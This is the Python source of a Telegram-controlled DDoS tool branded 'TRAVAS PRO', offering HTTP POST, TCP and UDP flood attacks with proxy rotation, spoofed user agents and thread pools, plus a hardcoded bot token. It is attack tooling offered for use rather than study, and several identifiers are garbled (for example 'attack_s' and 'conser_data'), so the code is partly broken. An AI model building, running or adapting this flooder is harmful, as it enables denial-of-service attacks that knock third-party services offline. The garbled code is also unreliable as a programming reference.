import os
import sys
import time
import random
import socket
import threading
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor

try:
    import telegram
    from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
    from telegram.ext import Updater, CommandHandler, CallbackQueryHandler, CallbackContext, MessageHandler, Filters
except ImportError:
    print("Required libraries not found. Please run: pip install python-telegram-bot requests")
    sys.exit(1)

BOT_TOKEN = '8269184996:AAEcAO34vSEsymOdSalXxz1CYsHuIb2ki28'
OWNER_ID = 7595632101

active_attacks = {}
attack_stats = {}

class Colors:
    HEADER = '\033[95m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    GREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def banner():
    print(f"""
{Colors.BOLD}{Colors.CYAN}
╔══════════════════════════════════════════════════════╗
║                                                      ║
║    TRAVAS PRO - DDoS Control Panel v3.0                   ║
║    Telegram-Integrated Network Stresser              ║
║    High-Power Multi-Vector Attack Engine             ║
║                                                      ║
╚══════════════════════════════════════════════════════╝
{Colors.ENDC}
    """)

def load_proxies(filename="proxy.txt"):
    try:
        with open(filename, 'r') as f:
            proxies = [line.strip() for line in f if line.strip()]
        if not proxies:
            print(f"{Colors.FAIL}[-] proxy.txt is empty. Using direct connection.{Colors.ENDC}")
            return [None]
        print(f"{Colors.GREEN}[+] Loaded {len(proxies)} proxies.{Colors.ENDC}")
        return proxies
    except FileNotFoundError:
        print(f"{Colors.WARNING}[!] proxy.txt not found. Using direct connection.{Colors.ENDC}")
        return [None]

def load_user_agents(filename="user_agents.txt"):
    try:
        with open(filename, 'r') as f:
            user_agents = [line.strip() for line in f if line.strip()]
        if not user_agents:
            print(f"{Colors.FAIL}[-] user_agents.txt is empty. Using default UA.{Colors.ENDC}")
            return ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"]
        print(f"{Colors.GREEN}[+] Loaded {len(user_agents)} user agents.{Colors.ENDC}")
        return user_agents
    except FileNotFoundError:
        print(f"{Colors.WARNING}[!] user_agents.txt not found. Using default UA.{Colors.ENDC}")
        return ["Mozilla/5.0 (s NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"]

PROXIES = load_proxies()
USER_AGENTS = load_user_agents()

def http_flood(target, duration, thread_id):
    global attack_stats
    url = target
    end_time = time.time() + duration
    payload = urllib.parse.urlencode({'foo': 'bar' * 1000}).encode()
    headers = {
        'User-Agent': random.choice(USER_AGENTS),
        'Accept-Language': 'en-US,en;q=0.9',
        'Accept-Encoding': 'gzip, deflate, br',
        'Connection': 'keep-alive',
        'Upgrade-Insecure-Requests': '1',
    }
    req = urllib.request.Request(url, data=payload, headers=headers, method='POST')

    while time.time() < end_time:
        if not active_attacks.get(OWNER_ID, False):
            break
        try:
            proxy = random.choice(PROXIES)
            if proxy:
                proxy_handler = urllib.request.ProxyHandler({'http': f'http://{proxy}', 'https': f'http://{proxy}'})
                opener = urllib.request.build_opener(proxy_handler)
                urllib.request.install_opener(opener)
            
            urllib.request.urlopen(req, timeout=5)
            attack_stats[thread_id] = attack_stats.get(thread_id, 0) + 1
        except Exception:
            pass

def tcp_flood(target_ip, target_port, duration, thread_id):
    global attack_s
    end_time = time.time() + duration
    packet = random._urandom(1024)
    
    while time.time() < end_time:
        if not active_attacks.get(OWNER_ID, False):
            break
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((target_ip, target_port))
            s.send(packet)
            s.close()
            attack_stats[thread_id] = attack_stats.get(thread_id, 0) + 1
        except Exception:
            pass

def udp_flood(target_ip, target_port, duration, thread_id):
    global attack_stats
    end_time = time.time() + duration
    packet = random._urandom(1024)

    while time.time() < end_time:
        if not active_attacks.get(OWNER_ID, False):
            break
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.sendto(packet, (target_ip, target_port))
            attack_stats[thread_id] = attack_stats.get(thread_id, 0) + 1
        except Exception:
            pass

def start_attack(update: Update, context: CallbackContext):
    query = update.callback_query
    query.answer()

    user_id = update.effective_user.id
    if user_id != OWNER_ID:
        query.edit_message_text(text="You are not authorized to use this command.")
        return

    attack_type = query.data
    if attack_type == 'http':
        msg = ("Please proviarget URL, duration (in seconds), and threads.\n"
               "Example: `https://example.com 60 500`")
        query.edit_message_text(text=msg)
        context.user_data['awaiting_attack_params'] = {'type': 'http'}
    elif attack_type == 'tcp':
        msg = ("Please provide the target IP, port, duration (in seconds), and threads.\n"
               "Example: `1.2.3.4 80 60 500`")
        query.edit_message_text(text=msg)
        context.user_data['awaiting_attack_params'] = {'type': 'tcp'}
    elif attack_type == 'udp':
        msg = ("Please provide the target IP, port, duration (in seconds), and threads.\n"
               "Example: `1.2.3.4 80 60 500`")
        query.edit_message_text(text=msg)
        context.user_data['awaiting_attack_params'] = {'type': 'udp'}
    elif attack_type == 'stop':
        if user_id in active_attacks and active_attacks[user_id]:
            active_attacks[user_id] = False
            del active_attacks[user_id]
            query.edit_message_text(text="All attacks have been stopped.")
        else:
            query.edit_message_text(text="No active attacks to stop.")

def handle_message(update: Update, context: CallbackContext):
    global attack_stats
    user_id = update.effective_user.id
    if user_id != OWNER_ID:
        return

    if 'awaiting_attack_params' not in conser_data:
        return

    params = context.user_data['awaiting_attack_params']
    attack_type = params['type']
    text = update.message.text
    parts = text.split()

    try:
        if attack_type == 'http':
            if len(parts) != 3:
                update.message.reply_text("Invalid format. Use: `URL duration threads`")
                return
            target, duration, threads = parts
            duration = int(duration)
            threads = int(threads)
        elif attack_type in ['tcp', 'udp']:
            if len(parts) != 4:
                update.message.reply_text("Invalid format. Use: `IP port duration threads`")
                return
            target_ip, target_port, duration, threads = parts
            target_port = int(target_port)
            duration = int(duration)
            threads = int(threads)
            target = f"{target_ip}:{target_port}"

        if user_id in active_attacks and active_attacks[user_id]:
            update.message.reply_text("An attack is already running. Please stop it first.")
            return

        active_attacks[user_id] = True
        attack_stats.clear()
        update.message.reply_text(f"🚀 **Attack Started!**\n\n"
                                  f"**Target:** `{target}`\n"
                                  f"**Method:** `{attack_type.upper()}`\n"
                                  f"**Threads:** `{threads}`\n"
                                  f"**Duration:** `{duration}s`\n\n"
                                  f"Press /stop the attack.", parse_mode='Markdown')

        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = []
            for i in range(threads):
                if attack_type == 'http':
                    futures.append(executor.submit(http_flood, target, duration, i))
                elif attack_type == 'tcp':
                    futures.append(executor.submit(tcp_flood, target_ip, target_port, duration, i))
                elif attack_type == 'udp':
                    futures.append(executor.submit(udp_flood, target_ip, target_port, duration, i))

            for future in futures:
                future.result()

        total_requests = sum(attack_stats.values())
        if user_id in active_attacks:
            del active_attacks[user_id]

        update.message.reply_text(f"✅ **Attack Finished!**\n\n"
                                  f"**Total Requests/Packets Sent:** `{total_requests}`", parse_mode='Markdown')

    except (ValueError, IndexError):
        update.message.reply_text("Invalid parameters. Please check the format and try again.")
    finally:
        if 'awaiting_attack_params' in context.user_data:
            del context.user_data['awaiting_attack_params']

def menu(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id != OWNER_ID:
        update.message.reply_text("Unauthorized access.")
        return
    keyboard = [
        [InlineKeyboardButton("🌐 HTTP Flood (POST)", callback_data='http')],
        [InlineKeyboardButton("⚡ TCP Flood", callback_data='tcp')],
        [InlineKeyboardButton("💣 UDP Flood", callback_data='udp')],
        [InlineKeyboardButton("🛑 Stop All Attacks", callback_data='stop')]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    update.message.reply_text('🔥 **TRAVAS PRO DDoS Panel v3.0** 🔥\n\nChoose an attack type:', reply_markup=reply_markup, parse_mode='Markdown')

def stop_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id != OWNER_ID:
        update.message.reply_text("Unauthorized access.")
        return

    if user_id in active_attacks and active_attacks[user_id]:
        active_attacks[user_id] = False
        del active_attacks[user_id]
        update.message.reply_text("All attacks have been stopped.")
    else:
        update.message.reply_text("No active attacks to stop.")

def main():
    clear()
    banner()
    print(f"{Colors.GREEN}[+] Bot is starting...{Colors.ENDC}")
    print(f"{Colors.CYAN}[+] Waiting for commands from Telegram...{Colors.ENDC}")
    print(f"{Colors.WARNING}[!] Ensure 'proxy.txt' and 'user_agents.txt' are in the same directory.{CoNDC}")

    updater = Updater(BOT_TOKEN, use_context=True)
    dp = updater.dispatcher

    dp.add_handler(CommandHandler('start', menu))
    dp.add_handler(CommandHandler('menu', menu))
    dp.add_handler(CommandHandler('attack', menu))
    dp.add_handler(CommandHandler('stop', stop_command))
    dp.add_handler(CallbackQueryHandler(start_attack))
    dp.add_handler(CallbackQueryHandler(start_attack, pattern='^(http|tcp|udp|stop)$'))
    dp.add_handler(MessageHandler(Filters.text & ~Filters.command, handle_message))

    updater.start_polling()
    updater.idle()

if __name__ == '__main__':
    main()
